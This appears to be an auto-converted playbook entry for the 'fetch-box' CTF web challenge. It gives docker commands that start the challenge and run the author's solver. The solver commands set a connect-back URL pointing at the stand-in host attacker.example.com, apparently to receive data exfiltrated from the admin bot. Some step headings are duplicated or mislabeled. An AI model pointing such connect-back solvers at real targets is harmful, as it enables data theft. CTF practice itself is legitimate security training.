---
id: challenge-fetch-box-dbcee3
name: fetch-box
description: A client-side sandbox challenge! Challenge: http://fetch-box.asisctf.com:3000 Admin bot: http://fetch-box.asisctf.com:1337
category: web
triggers: [fetch-box, general, my ctf challenges]
tools: [docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-2dbca3a5ca5f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# fetch-box

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-my-ctf-challenges-2dbca3a5ca5f.json` (`TECH-5E358A220E2A8F6A`)
**Source validation:** `imported`

## When to use

- fetch-box
- general
- My CTF Challenges

## Steps

### 1. Usage

Launch a challenge server: Run the author's solver:

```bash
cd challenge
docker compose up
```

### 2. Usage (command 2)

Launch a challenge server: Run the author's solver:

```bash
docker run -it --rm \
    -e BOT_BASE_URL=http://localhost:1337 \
    -e WEB_BASE_URL=http://localhost:1337 \
    -e CONNECTBACK_URL=http://attacker.example.com \
    -p 8080:8080 --network=host \
    (docker build -q ./solution)
```

### 3. Usage (command 2)

Launch a challenge server: Run the author's solver:

```bash
docker run -it --rm \
    -e BOT_BASE_URL=http://localhost:1337 \
    -e CONNECTBACK_URL=http://attacker.example.com \
    -p 8080:8080 --network=host \
    (docker build -q ./solution)
```

## Placeholders to review

`BOT_BASE_URL`, `WEB_BASE_URL`, `CONNECTBACK_URL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
